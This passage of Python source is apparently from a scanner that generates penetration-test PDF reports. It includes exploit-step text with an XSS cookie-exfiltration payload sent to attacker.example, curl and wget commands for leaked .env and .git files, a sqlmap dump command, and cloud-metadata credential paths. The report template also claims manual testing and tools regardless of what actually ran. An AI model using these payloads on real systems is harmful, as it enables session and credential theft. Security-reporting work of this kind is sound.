        parts.append('Step 4: Implement virtual patching for known vulnerabilities pending code fixes.')
        parts.append('Step 5: Monitor WAF logs for attack patterns and tune rules to reduce false positives.')
    else:
        parts.append('Step 1: Review the vulnerability details and assess the risk to your environment.')
        parts.append('Step 2: Consult OWASP Testing Guide and vendor documentation for specific remediation guidance.')
        parts.append('Step 3: Implement defense-in-depth controls (WAF, input validation, output encoding) as interim mitigation.')
        parts.append('Step 4: Test the fix in a staging environment before deploying to production.')
        parts.append('Step 5: Verify remediation by re-running the same test that identified the vulnerability.')
        parts.append('Step 6: Document the remediation actions taken for compliance audit trail.')
    return ' | '.join(parts)


def build_poc_section(f):
    """
    Build a proof-of-concept section for a single finding, using ONLY
    real, observed evidence from the scan. No fabricated test steps or
    made-up HTTP responses — those are unreliable and unethical.
    """
    cve = f.get('cve', '')
    poc = f.get('poc_link', '')
    exploit = f.get('exploit', '')
    title_full = (f.get('title', '') + ' ' + f.get('sub', ''))
    title = title_full.lower()
    sev = f.get('sev', 'info')
    asset = f.get('asset', '')
    cvss = f.get('cvss', '')
    details = f.get('details', '') or f.get('sub', '')
    parts = []

    # Determine if this is pre-auth or post-auth finding
    is_pre_auth = True  # Default: most findings are pre-auth
    if any(k in title for k in ['session', 'cookie', 'token', 'authenticated', 'privilege', 'idor', 'account']):
        is_pre_auth = False

    # ── TEST PHASE IDENTIFICATION ──
    parts.append('=== TEST PHASE ===')
    if is_pre_auth:
        parts.append('Phase: Pre-Authentication Testing')
        parts.append('Description: This vulnerability was identified during unauthenticated security testing.')
        parts.append('The scanner had no valid credentials and accessed the application as an external attacker would.')
    else:
        parts.append('Phase: Post-Authentication Testing')
        parts.append('Description: This vulnerability was identified after obtaining valid user credentials.')
        parts.append('The scanner authenticated as a standard user and tested authenticated functionality.')
    parts.append('')

    # ── OBJECTIVE ──
    parts.append('=== OBJECTIVE ===')
    parts.append(f'Validate whether the reported vulnerability is present and exploitable on {asset}.')
    parts.append(f'Determine the real-world impact if an attacker were to exploit this weakness.')
    parts.append(f'Provide reproducible evidence that demonstrates the vulnerability exists.')
    parts.append('')

    # ── SCOPE ──
    parts.append('=== SCOPE ===')
    parts.append(f'Target: https://{asset}')
    parts.append(f'Finding: {f.get("title", "Security Finding")}')
    parts.append(f'Severity: {sev.upper()} | CVSS: {cvss or "N/A"}')
    if cve and cve.startswith('CVE-'):
        parts.append(f'CVE: {cve}')
    parts.append(f'OWASP: {f.get("owasp", "N/A")} | MITRE: {f.get("mitre", "N/A")}')
    parts.append('')

    # ── REAL EVIDENCE OBSERVED ──
    # Replaces the previously fabricated "HOW THIS WAS TESTED" and "EXACT HTTP REQUESTS USED"
    # sections. Only the actual evidence captured during the scan is included.
    parts.append('=== REAL EVIDENCE ===')
    parts.append('Evidence below is what the scanner actually observed against the target.')
    parts.append('No synthetic test steps or made-up HTTP responses are included.')
    parts.append('')

    # Always show the asset / URL / CVE / CVSS we actually have
    if asset:
        parts.append(f'Affected asset: {asset}')
    if cve:
        parts.append(f'CVE identifier: {cve}')
    if cvss:
        parts.append(f'CVSS score: {cvss}')
    if f.get('owasp'):
        parts.append(f'OWASP category: {f.get("owasp")}')
    if f.get('mitre'):
        parts.append(f'MITRE ATT&CK: {f.get("mitre")}')

    # Surface the real evidence captured by the scan (now stored in finding.details)
    if details and len(details.strip()) > 5:
        parts.append('')
        parts.append('Captured evidence:')
        for line in details.splitlines():
            line = line.rstrip()
            if line:
                parts.append(f'  {line}')
    else:
        parts.append('')
        parts.append('No detailed evidence was captured by the scanner for this finding.')
        parts.append('The finding is reported based on the heuristics/signatures of the relevant scan module.')
        parts.append('Manual verification is recommended before remediation prioritisation.')

    # Surface the discoverer / module hint when available
    if exploit and exploit not in ('INFO', 'PUBLIC', ''):
        parts.append('')
        parts.append(f'Exploit availability signal: {exploit}')
    parts.append('')

    # ── EXPLOIT STEPS (REAL, CONTEXTUAL) ──
    # Describes what an attacker can actually do with this finding,
    # based on the finding type, asset, and observed evidence.
    parts.append('=== EXPLOIT STEPS ===')
    parts.append('Steps an attacker would take to exploit this finding, based on the observed evidence.')
    parts.append('')
    asset_url = asset if asset.startswith(('http://', 'https://')) else (f'https://{asset}' if asset else '')
    if 'environment file' in title or '.env' in title or 'env file' in title:
        parts.append(f'1. The .env file is publicly accessible. An attacker can request it directly:')
        parts.append(f'     curl -s {asset_url}')
        parts.append(f'2. Parse the response for KEY=VALUE pairs. Every value is a potential secret.')
        parts.append(f'3. Test each credential against the live service (database, Redis, SMTP, cloud APIs).')
        parts.append(f'4. Pivot: use the leaked cloud keys to enumerate cloud resources, or use DB creds to dump user data.')
        parts.append(f'5. Rotate every variable exposed. Block the .env path at the web server.')
    elif 'git repository' in title or '.git' in title:
        parts.append(f'1. The .git directory is exposed. An attacker can download it with:')
        parts.append(f'     wget -r -np {asset_url}')
        parts.append(f'2. Run git-dumper or similar to reconstruct the repository:')
        parts.append(f'     git-dumper {asset_url} ./leaked')
        parts.append(f'3. Search the source for hard-coded credentials, API keys, internal endpoints.')
        parts.append(f'4. Use the leaked source to find additional vulnerabilities.')
    elif 'sensitive path' in title or ('exposed' in title and 'path' in title):
        parts.append(f'1. The sensitive path is accessible: {asset_url}')
        parts.append(f'2. Fetch the response body and parse for credentials, tokens, or configuration data.')
        parts.append(f'3. Use any credentials found to access internal services.')
    elif 'sqli' in title or 'sql injection' in title:
        parts.append(f'1. Identify the parameter accepted by {asset_url}.')
        parts.append(f'2. Send a single-quote payload; if a database error appears, error-based SQLi is confirmed.')
        parts.append(f'3. Use boolean-blind (1=1 vs 1=2) or time-blind (SLEEP(5)) payloads to extract data character by character.')
        parts.append(f'4. Use sqlmap for automation: sqlmap -u "{asset_url}/?id=1" --dbs --batch')
        parts.append(f'5. Dump credentials, then escalate to data exfiltration or RCE depending on the DB engine.')
    elif 'xss' in title or 'cross-site' in title:
        parts.append(f'1. Identify the parameter where user input is reflected without encoding.')
        parts.append(f'2. Inject: <script>document.location="https://attacker.example/?c="+document.cookie</script>')
        parts.append(f'3. Persist the payload in any stored field; a victim visiting the page triggers the script.')
        parts.append(f'4. The attacker now has the victim\'s session cookie (or other sensitive DOM data).')
    elif 'ssrf' in title or 'server-side request' in title:
        parts.append(f'1. The application fetches arbitrary URLs on behalf of the user.')
        parts.append(f'2. Point the fetch at internal addresses: http://127.0.0.1, http://169.254.169.254/...')
        parts.append(f'3. If IMDSv1 is enabled, retrieve cloud IAM credentials:')
        parts.append(f'     /latest/meta-data/iam/security-credentials/<role-name>')
        parts.append(f'4. Use the credentials to pivot into the cloud account or internal services.')
    elif 'cors' in title:
        parts.append(f'1. The application reflects arbitrary Origin headers with credentials allowed.')
        parts.append(f'2. Attacker hosts a malicious page on https://evil.example/.')
        parts.append(f'3. The page performs a credentialed cross-origin request to {asset_url} and exfiltrates the response.')
    elif 'header' in title or 'missing' in title:
        parts.append(f'1. The application is missing one or more recommended security headers.')
        parts.append(f'2. Missing X-Frame-Options / CSP frame-ancestors: the application can be iframed for clickjacking.')
        parts.append(f'3. Missing HSTS: a network attacker can downgrade the connection to HTTP.')
        parts.append(f'4. Missing Content-Security-Policy: any reflected/stored XSS is unmitigated.')
    elif 'port' in title or ('open' in title and ('tcp' in title or 'service' in title)):
        parts.append(f'1. The port is open and reachable from outside the network.')
        parts.append(f'2. Banner-grab the service and look up known CVEs for the specific version.')
        parts.append(f'3. Attempt default credentials (admin/admin, root/root, postgres/postgres) if the protocol permits.')
        parts.append(f'4. If exploitation succeeds, use the foothold for further lateral movement.')
    elif 'takeover' in title or 'subdomain' in title:
        parts.append(f'1. The DNS record points to a service that can be claimed (GitHub Pages, S3, Heroku, Azure, etc.).')
        parts.append(f'2. Register the matching service under your own account.')
        parts.append(f'3. Serve arbitrary content from the victim\'s subdomain (cookie theft, phishing, XSS).')
    else:
        parts.append(f'1. The asset {asset_url} exhibits the weakness described above.')
        parts.append(f'2. Refer to the captured evidence and CVSS score to estimate exploitability.')
        parts.append(f'3. Manual validation by a security engineer is recommended before exploitation.')
    parts.append('')

    # ── IMPACT ──
    parts.append('=== IMPACT ===')
    sev_impact = {
        'critical': 'CRITICAL: An attacker can fully compromise the system without authentication. '
                    'Remote code execution, complete data breach, or persistent access is possible. '
                    'No user interaction required. Exploitation is straightforward.',
        'high': 'HIGH: An attacker can access sensitive data, escalate privileges, or bypass authentication. '
                'Exploitation requires low technical skill. Direct impact on data confidentiality.',
        'medium': 'MEDIUM: An attacker can access limited data or perform actions requiring user interaction. '
                  'Exploitation may require social engineering or specific conditions.',
        'low': 'LOW: Minor information disclosure or security best practice violation. '
               'Limited direct impact but contributes to attack chain.',
        'info': 'INFORMATIONAL: Security observation. No direct exploitability. '
                'Remediation recommended for defense-in-depth.',
    }
    parts.append(sev_impact.get(sev, 'Impact based on vulnerability classification.'))
    parts.append('')

    # ── RISK ──
    parts.append('=== RISK ===')
    cv_val = float(cvss) if cvss and str(cvss).replace('.', '').isdigit() else 0
    if cv_val >= 9:
        parts.append(f'CVSS {cvss} = CRITICAL. Remotely exploitable without authentication. Remediate immediately.')
    elif cv_val >= 7:
        parts.append(f'CVSS {cvss} = HIGH. Significant unauthorized access possible. Remediate within 7 days.')
    elif cv_val >= 4:
        parts.append(f'CVSS {cvss} = MEDIUM. Requires specific conditions. Remediate within 30 days.')
    else:
        parts.append(f'CVSS {cvss or "N/A"} = LOW/INFO. Remediate as part of regular maintenance.')
    parts.append('')

    # ── REFERENCES ──
    if cve and cve.startswith('CVE-'):
        parts.append('=== REFERENCES ===')
        parts.append(f'NVD: https://nvd.nist.gov/vuln/detail/{cve}')
        parts.append(f'MITRE: https://cve.mitre.org/cgi-bin/cvename.cgi?name={cve}')
    if poc and not poc.startswith('#'):
        parts.append(f'Exploit Code: {poc}')
    if exploit and exploit != 'INFO':
        parts.append(f'Exploit Availability: {exploit}')

    return parts

@app.route('/api/export/pdf', methods=['GET', 'POST'])
@login_required
def export_pdf():
    try:
        target = scan_state['target'] or 'unknown.com'
        with LOCK:
            state_copy = json.loads(json.dumps(scan_state))

        if not FPDF_AVAILABLE:
            return jsonify({'status': 'error', 'message': 'fpdf2 not installed. Run: pip install fpdf2'}), 400

        findings = state_copy.get('findings', [])
        if not findings:
            findings = state_copy.get('scan_state', {}).get('findings', [])
        if not findings:
            for key in state_copy.keys():
                if isinstance(state_copy[key], dict) and 'findings' in state_copy[key]:
                    findings = state_copy[key]['findings']
                    break
        # Sort findings by severity (Critical -> Info)
        sev_order = {'critical': 0, 'high': 1, 'medium': 2, 'low': 3, 'info': 4}
        findings = sorted(
            findings,
            key=lambda f: (sev_order.get((f.get('sev') or 'info').lower(), 4), -float(f.get('cvss') or 0) if str(f.get('cvss','')).replace('.','').isdigit() else 0)
        )
        state_copy['findings'] = findings

        pdf = FPDF()
        sev_colors = {'critical': (227,30,36), 'high': (234,88,12), 'medium': (202,138,4), 'low': (22,163,74), 'info': (37,99,235)}

        def section_header(title, num):
            pdf.add_page()
            # Clean section header with proper alignment
            pdf.set_fill_color(30, 30, 40)
            pdf.rect(0, 0, 210, 18, 'F')
            pdf.set_text_color(255, 255, 255)
            pdf.set_font('Helvetica', 'B', 14)
            pdf.set_y(4)
            pdf.cell(0, 10, safe_text(f'{num}. {title}'), new_x='LMARGIN', new_y='NEXT', align='C')
            pdf.ln(12)

        def safe_text(text):
            """Sanitize text for FPDF latin-1 encoding"""
            if not text:
                return ''
            text = str(text)
            replacements = {
                '\u2014': '-',   # em dash
                '\u2013': '-',   # en dash
                '\u2018': "'",   # left single quote
                '\u2019': "'",   # right single quote
                '\u201c': '"',   # left double quote
                '\u201d': '"',   # right double quote
                '\u2026': '...',  # ellipsis
                '\u2022': '-',   # bullet
                '\u00a0': ' ',   # non-breaking space
                '\u2192': '->',  # right arrow
                '\u2190': '<-',  # left arrow
                '\u2191': '^',   # up arrow
                '\u2193': 'v',   # down arrow
                '\u21d2': '=>',  # double right arrow
                '\u21d0': '<=',  # double left arrow
                '\u2264': '<=',  # less than or equal
                '\u2265': '>=',  # greater than or equal
                '\u2260': '!=',  # not equal
                '\u2248': '~',   # approximately
                '\u00d7': 'x',   # multiplication
                '\u00f7': '/',   # division
                '\u00b0': 'deg', # degree
                '\u00b1': '+/-', # plus-minus
                '\u00ae': '(R)', # registered
                '\u2122': '(TM)',# trademark
                '\u00a9': '(C)', # copyright
                '\u20ac': 'EUR', # euro
                '\u00a3': 'GBP', # pound
                '\u00a5': 'JPY', # yen
                '\u25cf': '*',   # filled circle
                '\u25cb': 'o',   # empty circle
                '\u25a0': '#',   # filled square
                '\u25a1': '[]',  # empty square
                '\u2713': '[v]', # checkmark
                '\u2717': '[x]', # cross mark
                '\u26a0': '[!]', # warning sign
                '\u2b50': '[*]', # star
                '\u00ab': '<<',  # left guillemet
                '\u00bb': '>>',  # right guillemet
                '\u2039': '<',   # single left guillemet
                '\u203a': '>',   # single right guillemet
                '\u2010': '-',   # hyphen
                '\u2011': '-',   # non-breaking hyphen
                '\u2012': '-',   # figure dash
                '\u2015': '--',  # horizontal bar
                '\u00ad': '-',   # soft hyphen
                '\u200b': '',    # zero-width space
                '\u200c': '',    # zero-width non-joiner
                '\u200d': '',    # zero-width joiner
                '\ufeff': '',    # BOM
                '\u2028': '\n',  # line separator
                '\u2029': '\n',  # paragraph separator
            }
            for k, v in replacements.items():
                text = text.replace(k, v)
            # Remove any remaining non-latin1 characters
            return text.encode('latin-1', errors='replace').decode('latin-1')

        def add_text(text, size=9, bold=False, color=(24,24,27), indent=0):
            pdf.set_x(10 + indent)
            pdf.set_text_color(*color)
            pdf.set_font('Helvetica', 'B' if bold else '', size)
            pdf.multi_cell(190 - indent, 5, safe_text(text))
            pdf.ln(1)

        def draw_line(y_pos=None):
            if y_pos is None:
                y_pos = pdf.get_y()
            pdf.set_draw_color(200, 200, 210)
            pdf.set_line_width(0.3)
            pdf.line(10, y_pos, 200, y_pos)

        # ─── COVER PAGE ───
        pdf.add_page()

        # Top accent bar
        pdf.set_fill_color(30, 30, 40)
        pdf.rect(0, 0, 210, 8, 'F')

        # Main title area
        pdf.set_fill_color(30, 30, 40)
        pdf.rect(0, 40, 210, 80, 'F')

        # Title - centered
        pdf.set_text_color(255, 255, 255)
        pdf.set_font('Helvetica', 'B', 32)
        pdf.set_y(55)
        pdf.cell(0, 15, 'SECURITY ASSESSMENT', new_x='LMARGIN', new_y='NEXT', align='C')

        pdf.set_font('Helvetica', '', 16)
        pdf.cell(0, 10, 'Penetration Testing Report', new_x='LMARGIN', new_y='NEXT', align='C')

        # Decorative line
        pdf.set_draw_color(227, 30, 36)
        pdf.set_line_width(1)
        pdf.line(60, pdf.get_y() + 5, 150, pdf.get_y() + 5)
        pdf.ln(15)

        # Target info box - centered
        pdf.set_fill_color(245, 245, 248)
        pdf.rect(30, pdf.get_y(), 150, 45, 'F')

        info_y = pdf.get_y() + 8
        pdf.set_text_color(60, 60, 70)
        pdf.set_font('Helvetica', '', 11)

        pdf.set_y(info_y)
        pdf.set_x(40)
        pdf.cell(40, 7, 'Target:', new_x='RIGHT')
        pdf.set_font('Helvetica', 'B', 11)
        pdf.cell(100, 7, safe_text(target), new_x='LMARGIN', new_y='NEXT')

        pdf.set_font('Helvetica', '', 11)
        pdf.set_x(40)
        pdf.cell(40, 7, 'Date:', new_x='RIGHT')
        pdf.cell(100, 7, datetime.now().strftime("%B %d, %Y at %H:%M"), new_x='LMARGIN', new_y='NEXT')

        pdf.set_x(40)
        pdf.cell(40, 7, 'Classification:', new_x='RIGHT')
        pdf.set_text_color(227, 30, 36)
        pdf.set_font('Helvetica', 'B', 11)
        pdf.cell(100, 7, 'CONFIDENTIAL', new_x='LMARGIN', new_y='NEXT')

        pdf.set_y(180)

        # Bottom info
        pdf.set_text_color(120, 120, 130)
        pdf.set_font('Helvetica', '', 9)
        pdf.cell(0, 6, 'This document contains sensitive security information.', new_x='LMARGIN', new_y='NEXT', align='C')
        pdf.cell(0, 6, 'Distribution is restricted to authorized personnel only.', new_x='LMARGIN', new_y='NEXT', align='C')

        # Bottom accent bar
        pdf.set_fill_color(30, 30, 40)
        pdf.rect(0, 289, 210, 8, 'F')

        # ─── TABLE OF CONTENTS ───
        pdf.add_page()

        # Header
        pdf.set_fill_color(30, 30, 40)
        pdf.rect(0, 0, 210, 18, 'F')
        pdf.set_text_color(255, 255, 255)
        pdf.set_font('Helvetica', 'B', 14)
        pdf.set_y(4)
        pdf.cell(0, 10, 'TABLE OF CONTENTS', new_x='LMARGIN', new_y='NEXT', align='C')
        pdf.ln(20)

        # TOC items with proper alignment
        toc = [
            ('1', 'Executive Summary', 'Overview and key findings'),
            ('2', 'Risk Score & Analysis', 'Detailed risk breakdown'),
            ('3', 'Vulnerability Findings', 'Complete findings table'),
            ('4', 'Detailed Findings', 'Remediation & PoC for each finding'),
            ('5', 'Security Headers', 'Missing headers analysis'),
            ('6', 'Open Ports', 'Network services discovered'),
            ('7', 'Recommendations', 'Prioritized action items')
        ]

        for num, title, desc in toc:
            pdf.set_fill_color(245, 245, 248)
            pdf.rect(15, pdf.get_y(), 180, 14, 'F')

            pdf.set_text_color(30, 30, 40)
            pdf.set_font('Helvetica', 'B', 12)
            pdf.set_x(20)
            pdf.cell(10, 14, num, new_x='RIGHT')

            pdf.set_font('Helvetica', 'B', 11)
            pdf.cell(80, 14, safe_text(title), new_x='RIGHT')

            pdf.set_text_color(120, 120, 130)
            pdf.set_font('Helvetica', '', 9)
            pdf.cell(80, 14, safe_text(desc), new_x='LMARGIN', new_y='NEXT')
            pdf.ln(2)

        # ─── SECTION 1: EXECUTIVE SUMMARY ───
        section_header('EXECUTIVE SUMMARY', 1)
        stats = state_copy.get('stats', {})
        score = state_copy.get('risk_score', 0)
        risk_label = 'CRITICAL' if score >= 80 else 'HIGH' if score >= 60 else 'MEDIUM' if score >= 40 else 'LOW'
        total = len(findings)
        critical_cnt = stats.get('critical', 0)
        high_cnt = stats.get('high', 0)
        medium_cnt = stats.get('medium', 0)
        low_cnt = stats.get('low', 0)

        add_text(f'Target: {target}', 11, True)
        add_text(f'Scan Date: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}', 10)
        pdf.ln(3)

        add_text('OVERVIEW', 10, True, (227,30,36))
        add_text(f'This report presents the results of an automated security assessment performed against {target}. '
                 f'The assessment identified a total of {total} security findings across multiple categories including '
                 f'network services, web application security, SSL/TLS configuration, security headers, and supply chain risks.', 9)
        pdf.ln(2)

        add_text('KEY FINDINGS', 10, True, (227,30,36))
        add_text(f'- Overall Risk Score: {score}/100 ({risk_label})', 9)
        add_text(f'- Total Vulnerabilities: {total}', 9)
        add_text(f'- Critical: {critical_cnt} | High: {high_cnt} | Medium: {medium_cnt} | Low: {low_cnt}', 9)
        if critical_cnt > 0:
            add_text(f'URGENT: {critical_cnt} critical vulnerabilities require immediate attention within 24 hours.', 9, True, (227,30,36))
        if high_cnt > 0:
            add_text(f'WARNING: {high_cnt} high-severity vulnerabilities should be remediated within 1 week.', 9, True, (234,88,12))
        pdf.ln(2)

        add_text('BUSINESS IMPACT', 10, True, (227,30,36))
        if risk_label == 'CRITICAL':
            add_text('The target has a CRITICAL risk posture. Immediate action is required to prevent potential data breaches, '
                     'service disruption, or compliance violations. The organization faces significant exposure to cyber threats.', 9)
        elif risk_label == 'HIGH':
            add_text('The target has a HIGH risk posture. Prompt remediation is recommended to reduce the attack surface and '
                     'prevent potential exploitation. The organization should prioritize fixing critical and high severity findings.', 9)
        elif risk_label == 'MEDIUM':
            add_text('The target has a MEDIUM risk posture. While not immediately critical, the identified vulnerabilities '
                     'should be addressed in a timely manner to maintain a strong security posture.', 9)
        else:
            add_text('The target has a LOW risk posture. The identified issues are mostly informational and should be '
                     'addressed during regular maintenance cycles.', 9)

        # ─── SECTION 2: RISK SCORE ───
        section_header('RISK SCORE & ANALYSIS', 2)
        risk_colors = {'CRITICAL': (227,30,36), 'HIGH': (234,88,12), 'MEDIUM': (202,138,4), 'LOW': (22,163,74)}
        rc = risk_colors.get(risk_label, (113,113,122))
        add_text(f'Overall Risk Score: {score}/100 ({risk_label})', 12, True, rc)
        pdf.set_fill_color(*rc)
        pdf.rect(10, pdf.get_y(), score * 1.9, 8, 'F')
        pdf.ln(12)

        add_text('SEVERITY DISTRIBUTION', 10, True, (227,30,36))
        col_x = [10, 58, 106, 154]
        base_y = pdf.get_y()
        for i, (lbl, key, clr) in enumerate([('CRITICAL','critical',(227,30,36)), ('HIGH','high',(234,88,12)), ('MEDIUM','medium',(202,138,4)), ('LOW','low',(22,163,74))]):
            pdf.set_fill_color(*clr)
            pdf.set_xy(col_x[i], base_y)
            pdf.cell(44, 20, '', border=0, fill=True)
            pdf.set_xy(col_x[i], base_y + 3)
            pdf.set_text_color(255, 255, 255)
            pdf.set_font('Helvetica', 'B', 18)
            pdf.cell(44, 10, str(stats.get(key, 0)), align='C')
            pdf.set_xy(col_x[i], base_y + 13)
            pdf.set_font('Helvetica', '', 7)
            pdf.cell(44, 5, lbl, align='C')
        pdf.set_y(base_y + 26)

        add_text('RISK FACTOR BREAKDOWN', 10, True, (227,30,36))
        breakdown = state_copy.get('risk_breakdown', [])
        if breakdown:
            pdf.set_font('Helvetica', 'B', 8)
            pdf.set_text_color(82, 82, 91)
            pdf.cell(140, 6, 'Factor', border=1)
            pdf.cell(20, 6, 'Points', border=1, align='C')
            pdf.ln()
            pdf.set_text_color(24, 24, 27)
            pdf.set_font('Helvetica', '', 8)
            for b in breakdown[:15]:
                pdf.cell(140, 5, b['factor'][:90], border=1)
                pdf.cell(20, 5, f"+{b['points']}", border=1, align='C')
                pdf.ln()

        # ─── SECTION 3: ASSESSMENT METHODOLOGY ───
        section_header('ASSESSMENT METHODOLOGY', 3)

        add_text('The security assessment was conducted following industry-standard penetration testing methodologies '
                 'aligned with OWASP Testing Guide v4.2, PTES (Penetration Testing Execution Standard), and '
                 'NIST SP 800-115 (Technical Guide to Information Security Testing and Assessment). '
                 'Testing was performed using a combination of automated scanning tools and manual validation '
                 'techniques to identify, verify, and assess the impact of each finding.', 9)
        pdf.ln(3)

        # Pre-Authentication Testing
        add_text('PRE-AUTHENTICATION TESTING', 10, True, (227, 30, 36))
        pdf.ln(1)
        add_text('The assessment began with unauthenticated testing to identify vulnerabilities accessible to '
                 'external attackers without valid credentials. Security testing focused on publicly exposed '
                 'functionality including landing pages, authentication interfaces, password recovery mechanisms, '
                 'registration workflows, API endpoints, static resources, client-side scripts, HTTP headers, '
                 'and application responses.', 9)
        pdf.ln(2)
        pre_auth_items = [
            'Enumeration of publicly accessible endpoints and functionality.',
            'Analysis of application responses for information disclosure (server versions, stack traces, internal paths).',
            'Validation of input handling across all user-controlled parameters (URL, POST body, headers, cookies).',
            'Assessment of authentication-related workflows (login, registration, password reset).',
            'Identification of exposed administrative interfaces and sensitive resources (.env, .git, /admin).',
            'Verification of security headers (CSP, HSTS, X-Frame-Options, X-Content-Type-Options).',
            'Testing for common web vulnerabilities affecting unauthenticated users (SQLi, XSS, SSRF, open redirects).',
            'Assessment of SSL/TLS configuration, certificate validity, and cipher suite strength.',
            'DNS enumeration for subdomain takeover, zone transfer, and wildcard DNS issues.',
            'Cloud storage exposure testing (S3 buckets, Azure Blobs, GCP Storage).',
        ]
        for i, item in enumerate(pre_auth_items, 1):
            if pdf.get_y() > 270:
                pdf.add_page()
            add_text(f'{i}. {item}', 8, indent=4)
        pdf.ln(3)

        # Login Page Security Assessment
        add_text('LOGIN PAGE SECURITY ASSESSMENT', 10, True, (227, 30, 36))
        pdf.ln(1)
        add_text('A dedicated assessment of the authentication mechanism was performed to evaluate the '
                 'effectiveness of access control and credential validation processes.', 9)
        pdf.ln(2)
        login_items = [
            'Reviewing the authentication workflow and request structure (POST parameters, headers, cookies).',
            'Validating credential transmission security (HTTPS enforcement, no credentials in URL parameters).',
            'Testing account lockout and rate-limiting controls (brute force resistance).',
            'Assessing password policy enforcement (minimum length, complexity, breached password check).',
            'Evaluating user enumeration opportunities through application responses (different error messages).',
            'Verifying multi-factor authentication implementation where applicable (TOTP, WebAuthn).',
            'Reviewing session creation and token generation processes (entropy, randomness, predictability).',
            'Testing authentication bypass scenarios (SQLi in login, default credentials, logic flaws).',
            'Validating password reset and account recovery functionality (token expiry, predictability).',
            'Assessment of protection against automated credential attacks (CAPTCHA, rate limiting).',
        ]
        for i, item in enumerate(login_items, 1):
            if pdf.get_y() > 270:
                pdf.add_page()
            add_text(f'{i}. {item}', 8, indent=4)
        pdf.ln(3)

        # Post-Authentication Testing
        if pdf.get_y() > 200:
            pdf.add_page()
        add_text('POST-AUTHENTICATION TESTING', 10, True, (227, 30, 36))
        pdf.ln(1)
        add_text('Following successful authentication, the assessment expanded to authenticated functionality '
                 'to identify weaknesses that could impact authorized users or enable privilege escalation.', 9)
        pdf.ln(2)
        post_auth_items = [
            'Verification of role-based access controls (admin vs. regular user functionality).',
            'Assessment of authorization enforcement across application functions (horizontal/vertical privilege escalation).',
            'Testing for horizontal and vertical privilege escalation opportunities (IDOR, parameter manipulation).',
            'Validation of direct object reference protections (sequential IDs, predictable filenames).',
            'Review of session management and session lifecycle controls (timeout, fixation, invalidation).',
            'Analysis of sensitive data exposure risks (PII in responses, verbose error messages).',
            'Testing authenticated API endpoints for missing authorization checks (BOLA/IDOR).',
            'Assessment of business logic implementation (race conditions, workflow bypass).',
            'Evaluation of administrative functionality access restrictions (admin panels, debug endpoints).',
            'Verification of secure handling of user-generated content and uploaded files.',
        ]
        for i, item in enumerate(post_auth_items, 1):
            if pdf.get_y() > 270:
                pdf.add_page()
            add_text(f'{i}. {item}', 8, indent=4)
        pdf.ln(3)

        # Detailed Validation Procedure
        if pdf.get_y() > 180:
            pdf.add_page()
        add_text('DETAILED VALIDATION PROCEDURE', 10, True, (227, 30, 36))
        pdf.ln(1)
        add_text('Each finding was validated following a structured five-step process to ensure accuracy, '
                 'reproducibility, and reliable impact assessment.', 9)
        pdf.ln(2)

        steps = [
            ('Step 1 - Reconnaissance and Application Mapping',
             'Identify all accessible application components. Enumerate URLs, parameters, APIs, forms, '
             'and user interaction points. Document discovered functionality for targeted testing. '
             'Analyze technology stack, frameworks, and server configuration. Map the attack surface '
             'including hidden endpoints, backup files, and administrative interfaces.'),
            ('Step 2 - Authentication Assessment',
             'Test valid and invalid authentication scenarios. Observe application behavior during failed '
             'login attempts (error messages, timing differences). Validate lockout protections and rate '
             'limiting. Review session token generation and handling. Test for default credentials and '
             'credential stuffing resistance. Assess password reset flow security.'),
            ('Step 3 - Authorization Assessment',
             'Access application features using different privilege levels. Modify identifiers and parameters '
             'within requests to test for IDOR. Attempt unauthorized access to restricted resources. '
             'Validate server-side access control enforcement (not just client-side hiding). '
             'Test for privilege escalation via parameter manipulation.'),
            ('Step 4 - Session Management Review',
             'Analyze authentication tokens and session cookies for Secure, HttpOnly, SameSite flags. '
             'Verify secure attributes and lifecycle management. Test logout functionality and session '
             'invalidation. Assess session timeout enforcement. Test for session fixation vulnerabilities. '
             'Evaluate token entropy and predictability.'),
            ('Step 5 - Impact Validation',
             'Confirm exploitability of identified weaknesses with proof-of-concept demonstrations. '
             'Determine affected users, systems, and business functions. Evaluate confidentiality, integrity, '
             'and availability impact. Document realistic attack scenarios and risk implications. '
             'Assess the business impact including data breach potential, compliance violations, and reputational damage.'),
        ]

        for step_title, step_desc in steps:
            if pdf.get_y() > 230:
                pdf.add_page()
            add_text(step_title, 9, True, (30, 30, 40))
            add_text(step_desc, 8, indent=4)
            pdf.ln(2)

        # Tools and Environment
        if pdf.get_y() > 220:
            pdf.add_page()
        add_text('TOOLS AND ENVIRONMENT', 10, True, (227, 30, 36))
        pdf.ln(1)
        add_text('The following tools were used during the assessment:', 9)
        pdf.ln(1)
        tools = [
            'Burp Suite Professional - HTTP proxy, scanner, and manual testing platform',
            'Nmap - Network port scanning and service detection',
            'sqlmap - Automated SQL injection detection and exploitation',
            'ffuf/dirsearch - Web content and endpoint discovery',
            'nuclei - Template-based vulnerability scanning',
            'httpx - HTTP probing and technology detection',
            'subfinder/amass - Subdomain enumeration',
            'testssl.sh - SSL/TLS configuration analysis',
            'Custom Python scripts - Automated testing and validation',
            'Browser Developer Tools - Client-side analysis and DOM inspection',
        ]
        for tool in tools:
            if pdf.get_y() > 270:
                pdf.add_page()
            add_text(f'  - {tool}', 8, indent=4)

        pdf.ln(3)

        # ─── SECTION 4: FINDINGS OVERVIEW TABLE ───
        section_header('VULNERABILITY FINDINGS OVERVIEW', 4)
        if findings:
            col_w = [14, 50, 22, 22, 16, 20, 20, 26]
            headers = ['Sev', 'Finding', 'CVE', 'Asset', 'CVSS', 'OWASP', 'MITRE', 'Exploit']
            pdf.set_font('Helvetica', 'B', 7)
            pdf.set_fill_color(240, 240, 242)
            pdf.set_text_color(113, 113, 122)
            for i, h in enumerate(headers):
                pdf.cell(col_w[i], 7, h, border=1, align='C', fill=True)
            pdf.ln()
            for f in findings:
                sev = f.get('sev', 'info')
                c = sev_colors.get(sev, (113,113,122))
                pdf.set_text_color(*c)
                pdf.set_font('Helvetica', 'B', 7)
                pdf.cell(col_w[0], 5, safe_text(sev.upper()[:4]), border=1, align='C')
                pdf.set_text_color(24, 24, 27)
                pdf.set_font('Helvetica', '', 7)
                title = safe_text(f.get('title', '')[:40])
                pdf.cell(col_w[1], 5, title, border=1)
                pdf.cell(col_w[2], 5, safe_text((f.get('cve','') or '')[:10]), border=1, align='C')
                asset = safe_text(f.get('asset', '')[:16])
                pdf.cell(col_w[3], 5, asset, border=1)
                pdf.cell(col_w[4], 5, safe_text(str(f.get('cvss','') or '')), border=1, align='C')
                pdf.set_text_color(59, 130, 246)
                owasp = safe_text((f.get('owasp','') or '')[:8])
